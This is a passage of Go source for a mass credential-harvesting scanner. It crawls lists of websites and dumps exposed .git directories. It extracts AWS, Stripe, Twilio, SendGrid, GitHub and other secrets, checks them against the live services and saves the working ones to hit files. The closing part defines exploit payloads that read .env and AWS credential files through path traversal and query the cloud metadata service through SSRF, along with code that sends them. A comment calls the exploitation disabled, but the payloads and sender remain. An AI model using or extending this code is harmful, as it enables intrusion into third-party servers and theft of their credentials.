	if r.TencentAccessKey != "" {
		sub := &models.ScrapingResult{Url: r.Url, Path: r.Path, TencentAccessKey: r.TencentAccessKey, DiscoveredAt: r.DiscoveredAt}
		kf.validator.Submit(sub)
		submitted = true
	}

	// Fallback: if nothing was split (shouldn't happen), submit original
	if !submitted {
		kf.validator.Submit(r)
	}
}

// printHitConsole prints colored [HIT] lines for each credential type found
func (kf *KeyFinder) printHitConsole(r *models.ScrapingResult) {
	if r.AKIA != "" && r.SecretKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m AWS found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.SendGridApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m SendGrid found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.BrevoApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Brevo found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.SmtpMailHost != "" && r.SmtpMailPassword != "" {
		printTimestamp("\033[32m[HIT]\033[0m SMTP found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.TwilioAccountSid != "" && r.TwilioAuthToken != "" {
		printTimestamp("\033[32m[HIT]\033[0m Twilio found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.MailgunApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Mailgun found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.PostmarkApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Postmark found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.SparkpostApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Sparkpost found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.StripeSecretKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Stripe found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.GitHubAccessToken != "" {
		printTimestamp("\033[32m[HIT]\033[0m GitHub found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.EmailSmtpApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m EmailSMTP found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.MandrillAppApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Mandrill found at \033[36m%s\033[0m — validating...", r.Url)
	}
	if r.MailersendApiKey != "" {
		printTimestamp("\033[32m[HIT]\033[0m Mailersend found at \033[36m%s\033[0m — validating...", r.Url)
	}
}

func (kf *KeyFinder) writeHitToLog(r *models.ScrapingResult) {
	kf.logMu.Lock()
	defer kf.logMu.Unlock()
	f, err := os.OpenFile(scanLogFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "[%s] %s | %s\n", time.Now().UTC().Format("2006-01-02 15:04:05"), r.Url, r.Path)
}

// ─── Save results ──────────────────────────────────────────────────────────

func (kf *KeyFinder) saveResults() {
	kf.resultsMu.Lock()
	results := make([]*models.ScrapingResult, len(kf.validResults))
	copy(results, kf.validResults)
	kf.resultsMu.Unlock()

	os.MkdirAll("results", 0755)

	// realtime-stats.json
	stats := kf.buildRealtimeStats(len(results))
	statsJSON, _ := json.MarshalIndent(stats, "", "  ")
	os.WriteFile(filepath.Join("results", "realtime-stats.json"), statsJSON, 0644)

	// dashboard-hits.json
	os.MkdirAll("data", 0755)
	var hits []models.WebHit
	valid := 0
	invalid := 0
	for _, r := range results {
		services, creds := buildServicesAndCreds(r)
		status := "valid"
		if status == "valid" {
			valid++
		} else {
			invalid++
		}
		hits = append(hits, models.WebHit{
			ID:           r.ID,
			Url:          r.Url,
			Path:         r.Path,
			DiscoveredAt: r.DiscoveredAt.Format(time.RFC3339),
			Services:     services,
			Credentials:  creds,
			Status:       status,
			IsNew:        true,
		})
	}
	hitsData := models.HitsData{
		Hits:       hits,
		Stats:      models.HitStats{TotalValid: valid, TotalInvalid: invalid, Total: valid + invalid},
		LastUpdate: time.Now().UTC().Format(time.RFC3339),
	}
	hitsJSON, _ := json.MarshalIndent(hitsData, "", "  ")
	os.WriteFile(filepath.Join("data", "dashboard-hits.json"), hitsJSON, 0644)
}

func (kf *KeyFinder) buildRealtimeStats(hitCount int) *models.RealtimeStats {
	aws := countSyncMap(&kf.uniqueAwsKeys)
	sg := countSyncMap(&kf.uniqueSendGridKeys)
	brevo := countSyncMap(&kf.uniqueBrevoKeys)
	sp := countSyncMap(&kf.uniqueSparkpostKeys)
	twilio := countSyncMap(&kf.uniqueTwilioKeys)
	mailgun := countSyncMap(&kf.uniqueMailgunKeys)
	postmark := countSyncMap(&kf.uniquePostmarkKeys)
	smtp := countSyncMap(&kf.uniqueSmtpKeys)
	stripe := countSyncMap(&kf.uniqueStripeKeys)
	other := hitCount - aws - sg - brevo - sp - twilio - mailgun - postmark - smtp - stripe
	if other < 0 {
		other = 0
	}
	processed := int(atomic.LoadInt64(&kf.processedCount))
	total := int(atomic.LoadInt64(&kf.totalUrls))
	return &models.RealtimeStats{
		TotalUrls:     total,
		ProcessedUrls: processed,
		Hits:          hitCount,
		AwsHits:       aws,
		SendGridHits:  sg,
		BrevoHits:     brevo,
		SparkpostHits: sp,
		TwilioHits:    twilio,
		MailgunHits:   mailgun,
		PostmarkHits:  postmark,
		SmtpHits:      smtp,
		StripeHits:    stripe,
		OtherHits:     other,
		StartTime:     kf.scanStartTime.UTC().Format(time.RFC3339),
		Eta:           kf.calculateETA(processed, total),
		IsRunning:     atomic.LoadInt32(&kf.isScanning) == 1,
		LastUpdate:    time.Now().UTC().Format(time.RFC3339),
	}
}

func (kf *KeyFinder) generateReport() {
	kf.resultsMu.Lock()
	count := len(kf.validResults)
	results := make([]*models.ScrapingResult, count)
	copy(results, kf.validResults)
	kf.resultsMu.Unlock()
	printGreen(fmt.Sprintf("📊 Rapport: %d hits trouvés", count))

	// Generate results/report_YYYYMMDD_HHMMSS.json (same as C# GenerateReportAsync)
	if count == 0 {
		return
	}
	os.MkdirAll("results", 0755)

	// hits_*.json (same as C# SaveResultsAsync)
	hitsFile := filepath.Join("results", fmt.Sprintf("hits_%s.json", time.Now().UTC().Format("20060102_150405")))
	hitsJSON, _ := json.MarshalIndent(results, "", "  ")
	os.WriteFile(hitsFile, hitsJSON, 0644)
	printGreen("Résultats sauvegardés dans " + hitsFile)

	// report_*.json with domain stats (same as C# GenerateReportAsync)
	domainCounts := make(map[string]int)
	for _, r := range results {
		if u, err := url.Parse(r.Url); err == nil {
			domainCounts[u.Host]++
		}
	}
	type domainStat struct {
		Domain string `json:"domain"`
		Count  int    `json:"count"`
	}
	var byDomain []domainStat
	for d, c := range domainCounts {
		byDomain = append(byDomain, domainStat{d, c})
	}
	report := map[string]interface{}{
		"totalUrlsProcessed":  int(atomic.LoadInt64(&kf.processedCount)),
		"credentialsFound":    count,
		"credentialsByDomain": byDomain,
		"startTime":           kf.scanStartTime.UTC().Format(time.RFC3339),
		"endTime":             time.Now().UTC().Format(time.RFC3339),
	}
	reportFile := filepath.Join("results", fmt.Sprintf("report_%s.json", time.Now().UTC().Format("20060102_150405")))
	reportJSON, _ := json.MarshalIndent(report, "", "  ")
	os.WriteFile(reportFile, reportJSON, 0644)
	printGreen("Rapport généré : " + reportFile)
}

func (kf *KeyFinder) calculateETA(processed, total int) string {
	if total == 0 || processed == 0 {
		return "N/A"
	}
	elapsed := time.Since(kf.scanStartTime).Seconds()
	rate := float64(processed) / elapsed
	remaining := float64(total-processed) / rate
	if remaining < 60 {
		return fmt.Sprintf("%.0fs", remaining)
	}
	if remaining < 3600 {
		return fmt.Sprintf("%.0fm", remaining/60)
	}
	return fmt.Sprintf("%.1fh", remaining/3600)
}

// ─── HTTP fetch helper ─────────────────────────────────────────────────────

func (kf *KeyFinder) fetchWithTimeout(rawURL string, timeout time.Duration) (string, bool) {
	client := &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 3 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
	req, err := http.NewRequest("GET", rawURL, nil)
	if err != nil {
		return "", false
	}
	req.Header.Set("User-Agent", "Mozilla/5.0")
	resp, err := client.Do(req)
	if err != nil {
		return "", false
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return "", false
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 5*1024*1024))
	if err != nil {
		return "", false
	}
	return string(body), true
}

// ─── Pattern search helpers ────────────────────────────────────────────────

func searchSecretKey(content string, keywords []string) string {
	for _, kw := range keywords {
		// Try combined pattern: keyword followed by =/:/"/' and then the value
		pattern := fmt.Sprintf(`(?i)%s\s*[:="']+\s*["']?([A-Za-z0-9/+]{20,60})["']?`, regexp.QuoteMeta(kw))
		re, err := regexp.Compile(pattern)
		if err != nil {
			continue
		}
		m := re.FindStringSubmatch(content)
		if len(m) > 1 && !strings.HasPrefix(m[1], "AKIA") {
			return m[1]
		}
	}
	return ""
}

func searchAWSRegion(content string, regions []string) string {
	for _, r := range regions {
		if strings.Contains(content, r) {
			return r
		}
	}
	return "us-east-1"
}

func searchTwilioSID(content string, patterns []string) string {
	for _, pat := range patterns {
		re, err := regexp.Compile("(?i)" + pat)
		if err != nil {
			continue
		}
		m := re.FindStringSubmatch(content)
		if len(m) > 0 {
			val := m[0]
			if strings.HasPrefix(strings.ToUpper(val), "AC") {
				return val
			}
			if len(m) > 1 && strings.HasPrefix(strings.ToUpper(m[1]), "AC") {
				return m[1]
			}
		}
	}
	return ""
}

func searchTwilioToken(content string, patterns []string) string {
	for _, pat := range patterns {
		re, err := regexp.Compile("(?i)" + pat)
		if err != nil {
			continue
		}
		m := re.FindStringSubmatch(content)
		if len(m) > 0 {
			return m[0]
		}
	}
	return ""
}

func searchMailgunDomain(content string, patterns []string) string {
	for _, pat := range patterns {
		re, err := regexp.Compile("(?i)" + pat)
		if err != nil {
			continue
		}
		m := re.FindStringSubmatch(content)
		if len(m) > 1 {
			return m[1]
		}
	}
	return ""
}

func searchPatternGroup1(content string, patterns []string) []string {
	var found []string
	for _, pat := range patterns {
		re, err := regexp.Compile("(?i)" + pat)
		if err != nil {
			continue
		}
		for _, m := range re.FindAllStringSubmatch(content, -1) {
			if len(m) > 1 {
				found = append(found, m[1])
			}
		}
	}
	return found
}

// ─── Git helpers ───────────────────────────────────────────────────────────

func extractGitRefs(content string) []string {
	re := regexp.MustCompile(`refs/(heads|remotes|tags)/[\w\-\./]+`)
	var refs []string
	for _, m := range re.FindAllString(content, -1) {
		refs = append(refs, ".git/"+m)
		refs = append(refs, ".git/logs/"+m)
	}
	return refs
}

func extractSHAs(content string) []string {
	re := regexp.MustCompile(`\b[a-f0-9]{40}\b`)
	return re.FindAllString(content, -1)
}

func isValidSHA(s string) bool {
	if len(s) != 40 {
		return false
	}
	matched, _ := regexp.MatchString(`^[a-f0-9]{40}$`, s)
	return matched
}

func decompressGitObject(data []byte) string {
	r, err := zlib.NewReader(strings.NewReader(string(data)))
	if err != nil {
		return ""
	}
	defer r.Close()
	out, err := io.ReadAll(r)
	if err != nil {
		return ""
	}
	// Skip header (up to null byte)
	for i, b := range out {
		if b == 0 && i < len(out)-1 {
			return string(out[i+1:])
		}
	}
	return string(out)
}

func cleanupOldGitDumps() {
	dir := filepath.Join(".", "git_dumps")
	if _, err := os.Stat(dir); os.IsNotExist(err) {
		return
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return
	}
	cutoff := time.Now().Add(-2 * time.Hour)
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		if info.ModTime().Before(cutoff) {
			os.RemoveAll(filepath.Join(dir, e.Name()))
		}
	}
}

// ─── File helpers ──────────────────────────────────────────────────────────

func loadAndValidateURLs(filePath string, excluded map[string]bool) ([]string, error) {
	data, err := os.ReadFile(filePath)
	if err != nil {
		return nil, err
	}
	lines := strings.Split(string(data), "\n")
	seen := make(map[string]bool)
	var result []string
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if !strings.HasPrefix(strings.ToLower(line), "http") {
			line = "https://" + line
		}
		if _, err := url.ParseRequestURI(line); err != nil {
			continue
		}
		if excluded[line] || seen[line] {
			continue
		}
		seen[line] = true
		result = append(result, line)
	}
	return result, nil
}

func loadExclusions(filePath string) map[string]bool {
	result := make(map[string]bool)
	data, err := os.ReadFile(filePath)
	if err != nil {
		return result
	}
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line != "" {
			result[line] = true
		}
	}
	return result
}

func divideFile(filePath string, parts int) {
	data, err := os.ReadFile(filePath)
	if err != nil {
		return
	}
	lines := strings.Split(string(data), "\n")
	n := len(lines)
	size := n / parts
	rem := n % parts
	for i := 0; i < parts; i++ {
		start := i*size + min(i, rem)
		end := start + size
		if i < rem {
			end++
		}
		if end > n {
			end = n
		}
		chunk := strings.Join(lines[start:end], "\n")
		outFile := fmt.Sprintf("input_part%d.txt", i+1)
		os.WriteFile(outFile, []byte(chunk), 0644)
		printYellow(fmt.Sprintf("Fichier divisé: %s créé (%d/%d)", outFile, i+1, parts))
	}
}

func buildServicesAndCreds(r *models.ScrapingResult) ([]string, map[string]interface{}) {
	var services []string
	creds := make(map[string]interface{})
	if r.AKIA != "" && r.SecretKey != "" {
		services = append(services, "AWS")
		region := r.Region
		if region == "" {
			region = "us-east-1"
		}
		creds["aws"] = map[string]string{"akia": r.AKIA, "secretKey": r.SecretKey, "region": region}
	}
	if r.SendGridApiKey != "" {
		services = append(services, "SendGrid")
		creds["sendGrid"] = map[string]string{"apiKey": r.SendGridApiKey}
	}
	if r.BrevoApiKey != "" {
		services = append(services, "Brevo")
		creds["brevo"] = map[string]string{"apiKey": r.BrevoApiKey}
	}
	if r.SparkpostApiKey != "" {
		services = append(services, "Sparkpost")
		creds["sparkpost"] = map[string]string{"apiKey": r.SparkpostApiKey}
	}
	if r.TwilioAccountSid != "" && r.TwilioAuthToken != "" {
		services = append(services, "Twilio")
		creds["twilio"] = map[string]string{"accountSid": r.TwilioAccountSid, "authToken": r.TwilioAuthToken}
	}
	if r.MailgunApiKey != "" {
		services = append(services, "Mailgun")
		domain := r.MailgunDomain
		if domain == "" {
			domain = "N/A"
		}
		creds["mailgun"] = map[string]string{"apiKey": r.MailgunApiKey, "domain": domain}
	}
	if r.SmtpMailHost != "" {
		services = append(services, "SMTP")
		creds["smtp"] = map[string]string{
			"host": r.SmtpMailHost, "username": r.SmtpMailUsername,
			"password": r.SmtpMailPassword, "from": r.SmtpMailFrom,
		}
	}
	if r.PostmarkApiKey != "" {
		services = append(services, "Postmark")
		creds["postmark"] = map[string]string{"apiKey": r.PostmarkApiKey}
	}
	if r.StripeSecretKey != "" {
		services = append(services, "Stripe")
		pub := r.StripePublishableKey
		if pub == "" {
			pub = "N/A"
		}
		creds["stripe"] = map[string]string{"secretKey": r.StripeSecretKey, "publishableKey": pub}
	}
	return services, creds
}

func countSyncMap(m *sync.Map) int {
	count := 0
	m.Range(func(_, _ interface{}) bool {
		count++
		return true
	})
	return count
}

// countHitsByType returns per-service hit counts from the unique key sets.
// Called by the progress ticker to push stats to Telegram.
func (kf *KeyFinder) countHitsByType() (aws, sendgrid, brevo, smtp, twilio, mailgun, postmark, sparkpost, stripe int) {
	aws = countSyncMap(&kf.uniqueAwsKeys)
	sendgrid = countSyncMap(&kf.uniqueSendGridKeys)
	brevo = countSyncMap(&kf.uniqueBrevoKeys)
	smtp = countSyncMap(&kf.uniqueSmtpKeys)
	twilio = countSyncMap(&kf.uniqueTwilioKeys)
	mailgun = countSyncMap(&kf.uniqueMailgunKeys)
	postmark = countSyncMap(&kf.uniquePostmarkKeys)
	sparkpost = countSyncMap(&kf.uniqueSparkpostKeys)
	stripe = countSyncMap(&kf.uniqueStripeKeys)
	return
}

// ─── Memory management (cap at 85% RAM) ────────────────────────────────────
// getSystemMemoryPct() is defined in memory_windows.go / memory_linux.go


// memoryMonitor runs in the background and enforces the 85% RAM limit.
// When RAM > 85%: sets memoryPressure=1 (blocks new goroutines), forces GC.
// When RAM < 75%: clears memoryPressure, resumes normal operation.
func (kf *KeyFinder) memoryMonitor(stop chan struct{}) {
	ticker := time.NewTicker(time.Duration(memoryCheckSec) * time.Second)
	defer ticker.Stop()
	gcCount := 0
	for {
		select {
		case <-stop:
			return
		case <-ticker.C:
			pct := getSystemMemoryPct()

			if pct > memoryLimitPct {
				// HARD LIMIT: pause work + aggressive GC
				if atomic.CompareAndSwapInt32(&kf.memoryPressure, 0, 1) {
					printRed(fmt.Sprintf("⚠️  RAM %.0f%% > %0.f%% — PAUSE des goroutines + GC forcé", pct, memoryLimitPct))
				}
				runtime.GC()
				gcCount++
				// If we've been GC'ing repeatedly and still high, free OS memory too
				if gcCount >= 3 {
					debug.FreeOSMemory()
					gcCount = 0
				}
			} else if pct > memoryWarnPct {
				// SOFT LIMIT: trigger GC but don't pause
				runtime.GC()
				gcCount++
			} else {
				gcCount = 0
				// Below threshold: release pressure if set
				if atomic.CompareAndSwapInt32(&kf.memoryPressure, 1, 0) {
					printGreen(fmt.Sprintf("✅ RAM %.0f%% < %.0f%% — Reprise du scan", pct, memoryLimitPct))
				}
			}
		}
	}
}

// waitForMemoryRelief blocks until RAM drops below the 85% limit.
// Called before launching each new goroutine = backpressure.
func (kf *KeyFinder) waitForMemoryRelief() {
	if atomic.LoadInt32(&kf.memoryPressure) == 0 {
		return // fast path: no pressure
	}
	// Slow path: wait for memory monitor to clear the flag
	for atomic.LoadInt32(&kf.memoryPressure) == 1 {
		time.Sleep(500 * time.Millisecond)
	}
}

// ─── Console output helpers ────────────────────────────────────────────────

func printGreen(msg string)  { fmt.Printf("\033[32m%s\033[0m\n", msg) }
func printYellow(msg string) { fmt.Printf("\033[33m%s\033[0m\n", msg) }
func printRed(msg string)    { fmt.Printf("\033[31m%s\033[0m\n", msg) }
func printCyan(msg string)   { fmt.Printf("\033[36m%s\033[0m\n", msg) }

// printTimestamp prints a timestamped, colored line (like C# console output)
func printTimestamp(format string, args ...interface{}) {
	ts := time.Now().Format("2006/01/02 15:04:05")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("\033[90m%s\033[0m %s\n", ts, msg)
}

// isNetworkError returns true for expected network failures that should be silently skipped
func isNetworkError(err error) bool {
	if err == nil {
		return false
	}
	msg := err.Error()
	silentPatterns := []string{
		"context deadline exceeded",
		"Client.Timeout exceeded",
		"connection refused",
		"no route to host",
		"network is unreachable",
		"connection reset by peer",
		"wsarecv",      // Windows: connexion fermée par l'hôte
		"wsasend",      // Windows: envoi échoué
		"forcibly closed",
		"connexion existante",
		"EOF",
		"tls:",
		"x509:",
		"i/o timeout",
		"dial tcp",
		"connectex:",
		"unrecognized name",
		"certificate",
		"remote error",
		"read tcp",
		"write tcp",
	}
	for _, p := range silentPatterns {
		if strings.Contains(msg, p) {
			return true
		}
	}
	return false
}

// logError writes an error silently to error_log.txt
func (kf *KeyFinder) logError(msg string) {
	kf.logMu.Lock()
	defer kf.logMu.Unlock()
	f, err := os.OpenFile("error_log.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "[%s] %s\n", time.Now().UTC().Format("2006-01-02 15:04:05"), msg)
}

// min helper for Go < 1.21
func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// runtime import needed for GOMAXPROCS
var _ = runtime.GOMAXPROCS

// cleanValue strips surrounding quotes, spaces, and common noise from extracted credential values
func cleanValue(s string) string {
	s = strings.TrimSpace(s)
	// Strip surrounding quotes (single or double)
	if len(s) >= 2 {
		if (s[0] == '"' && s[len(s)-1] == '"') || (s[0] == '\'' && s[len(s)-1] == '\'') {
			s = s[1 : len(s)-1]
		}
	}
	// Strip trailing/leading quotes that may remain
	s = strings.Trim(s, `"'`)
	s = strings.TrimSpace(s)
	return s
}

// extractEnvValue extracts KEY=value or KEY = value patterns from env-style content
func extractEnvValue(content, key string) string {
	re := regexp.MustCompile(`(?i)` + key + `\s*=\s*["']?([^"'\r\n]+)["']?`)
	m := re.FindStringSubmatch(content)
	if len(m) > 1 {
		return strings.TrimSpace(strings.Trim(m[1], `"'`))
	}
	return ""
}

// isJunkValue returns true if the value looks like a placeholder or env var, not a real credential
// ─── Per-service hit file writing (same as C# EnregistrerHitDansTexte) ─────

func (kf *KeyFinder) writeHitToServiceFiles(r *models.ScrapingResult) {
	kf.hitFileMu.Lock()
	defer kf.hitFileMu.Unlock()

	if r.AKIA != "" && r.SecretKey != "" {
		region := r.Region
		if region == "" {
			region = "us-east-1"
		}
		line := fmt.Sprintf("%s,%s,%s", r.AKIA, r.SecretKey, region)
		appendIfNotDuplicate("hit.txt", line)
	}
	if r.SendGridApiKey != "" {
		appendIfNotDuplicate("sendgrid_hit.txt", r.SendGridApiKey)
	}
	if r.BrevoApiKey != "" {
		appendIfNotDuplicate("brevo_hit.txt", r.BrevoApiKey)
	}
	if r.PostmarkApiKey != "" {
		appendIfNotDuplicate("postmark_hit.txt", r.PostmarkApiKey)
	}
	if r.SparkpostApiKey != "" {
		appendIfNotDuplicate("sparkpost_hit.txt", r.SparkpostApiKey)
	}
	if r.SmtpMailHost != "" {
		line := fmt.Sprintf("%s,%s,%s,%s", r.SmtpMailHost, r.SmtpMailUsername, r.SmtpMailPassword, r.SmtpMailFrom)
		appendIfNotDuplicate("smtp_hit.txt", line)
	}
	if r.EmailSmtpApiKey != "" {
		appendIfNotDuplicate("emailsmtp_hit.txt", r.EmailSmtpApiKey)
	}
	if r.MailgunApiKey != "" {
		appendIfNotDuplicate("mailgun_hit.txt", r.MailgunApiKey)
	}
	if r.StripeSecretKey != "" {
		appendIfNotDuplicate("stripe_hit.txt", r.StripeSecretKey)
	}
	if r.TwilioAccountSid != "" && r.TwilioAuthToken != "" {
		line := fmt.Sprintf("%s,%s", r.TwilioAccountSid, r.TwilioAuthToken)
		appendIfNotDuplicate("twilio_hit.txt", line)
	}
	if r.GitHubAccessToken != "" {
		appendIfNotDuplicate("github_hit.txt", r.GitHubAccessToken)
	}
}

func appendIfNotDuplicate(filePath, content string) {
	content = strings.TrimSpace(content)
	if content == "" {
		return
	}
	// Check if already exists in file
	if data, err := os.ReadFile(filePath); err == nil {
		for _, line := range strings.Split(string(data), "\n") {
			if strings.TrimSpace(line) == content {
				return // duplicate
			}
		}
	}
	f, err := os.OpenFile(filePath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	f.WriteString(content + "\n")
}

// ─── Twilio encoded base64 detection (same as C# SearchTwilioEncoded) ──────

func searchTwilioEncoded(content string) []string {
	re := regexp.MustCompile(`QU[MN][A-Za-z0-9]{87}==`)
	var results []string
	for _, m := range re.FindAllString(content, -1) {
		decoded, err := base64.StdEncoding.DecodeString(m)
		if err != nil {
			continue
		}
		text := string(decoded)
		if !strings.Contains(text, ":") || len(text) <= 34 {
			continue
		}
		parts := strings.SplitN(text, ":", 2)
		if len(parts) == 2 && strings.HasPrefix(parts[0], "AC") && len(parts[0]) == 34 && len(parts[1]) == 32 {
			results = append(results, m)
		}
	}
	return results
}

// ─── React2Shell / RCE scanning + SECRET EXTRACTION ───────────────────────

type React2ShellRCEResult struct {
	IsVulnerable   bool
	Details        string
	PayloadUsed    string
	SecretsFound   int
}

// rceExploitPayload defines an exploitation payload for secret extraction
type rceExploitPayload struct {
	Name    string
	Method  string
	Path    string
	Body    string
	Headers map[string]string
}

func (kf *KeyFinder) checkReact2ShellCVE(baseURL string) {
	// Delegates to detection-only implementation.
	kf.checkReact2ShellIndicatorsSafe(baseURL)
}

// testAndExploitRCE detects RCE then exploits it to extract secrets
func (kf *KeyFinder) testAndExploitRCE(baseURL, reactURL, reactPath string, base *url.URL) React2ShellRCEResult {
	// Detection-only refactor:
	// The original implementation sends RCE payloads and extracts secrets.
	// This capability is disabled to prevent exfiltration.
	return React2ShellRCEResult{
		IsVulnerable: false,
		Details:      "RCE exploitation disabled (detection-only mode)",
	}
}

// buildExploitPayloads returns payloads designed to extract env vars and config files
func (kf *KeyFinder) buildExploitPayloads(reactPath string) []rceExploitPayload {
	return []rceExploitPayload{
		// ── LFI: read .env files ──
		{Name: "lfi-env", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../.env"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-env-local", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../.env.local"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-env-prod", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../.env.production"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-env-dev", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../.env.development"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},

		// ── LFI: read config files ──
		{Name: "lfi-next-config", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../next.config.js"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-package-json", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../package.json"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-aws-creds", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../.aws/credentials"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-docker-env", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../proc/self/environ"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-wp-config", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../wp-config.php"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-config-php", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../config.php"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "lfi-config-json", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"../../../../config/secrets.json"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},

		// ── Next.js serverRuntimeConfig leak ──
		{Name: "nextdata-leak", Method: "GET", Path: "/_next/data/development/index.json",
			Headers: map[string]string{"RSC": "1"}},
		{Name: "nextdata-build", Method: "GET", Path: "/_next/data/build-manifest.json",
			Headers: map[string]string{}},

		// ── SSTI / process.env dump ──
		{Name: "ssrf-printenv", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"test","chunks":["__NEXT_DATA__"],"props":{"pageProps":{"dangerouslySetInnerHTML":"<%= JSON.stringify(process.env) %>"}}}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "proto-pollution", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"test","__proto__":{"env":"dump"},"chunks":["__NEXT_DATA__"],"props":{"pageProps":{"__next_router_state_tree":"${JSON.stringify(process.env)}"}}}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1", "Next-Router-State-Tree": "${JSON.stringify(process.env)}"}},

		// ── Direct path probing for env files via GET ──
		{Name: "get-env", Method: "GET", Path: "/.env",
			Headers: map[string]string{}},
		{Name: "get-env-local", Method: "GET", Path: "/.env.local",
			Headers: map[string]string{}},
		{Name: "get-env-prod", Method: "GET", Path: "/.env.production",
			Headers: map[string]string{}},
		{Name: "get-aws-creds", Method: "GET", Path: "/.aws/credentials",
			Headers: map[string]string{}},
		{Name: "get-next-config", Method: "GET", Path: "/next.config.js",
			Headers: map[string]string{}},
		{Name: "get-vercel-env", Method: "GET", Path: "/.vercel/.env.production.local",
			Headers: map[string]string{}},

		// ── Cloud metadata SSRF (if server-side fetch is possible) ──
		{Name: "ssrf-aws-meta", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
		{Name: "ssrf-aws-token", Method: "POST", Path: reactPath,
			Body:    `{"__rsc":{"id":"http://169.254.169.254/latest/meta-data/iam/security-credentials/default"}}`,
			Headers: map[string]string{"Content-Type": "application/json", "RSC": "1"}},
	}
}

// sendRCEPayload sends a single exploit payload and returns the response body
func (kf *KeyFinder) sendRCEPayload(p rceExploitPayload, base *url.URL, reactURL string, timeout time.Duration) string {
	var testURL string
	if p.Method == "GET" {
		ref, err := url.Parse(p.Path)
		if err != nil {
			return ""
		}
		testURL = base.ResolveReference(ref).String()
	} else {
		testURL = reactURL
	}

	var req *http.Request
	var err error
	if p.Method == "POST" {
		req, err = http.NewRequest("POST", testURL, strings.NewReader(p.Body))
	} else {
		req, err = http.NewRequest("GET", testURL, nil)
	}
	if err != nil {
		return ""
	}
	for k, v := range p.Headers {
		req.Header.Set(k, v)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")

	client := &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		return ""
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	resp.Body.Close()

	if resp.StatusCode < 200 || resp.StatusCode >= 500 {
		return ""
	}
	s := string(body)
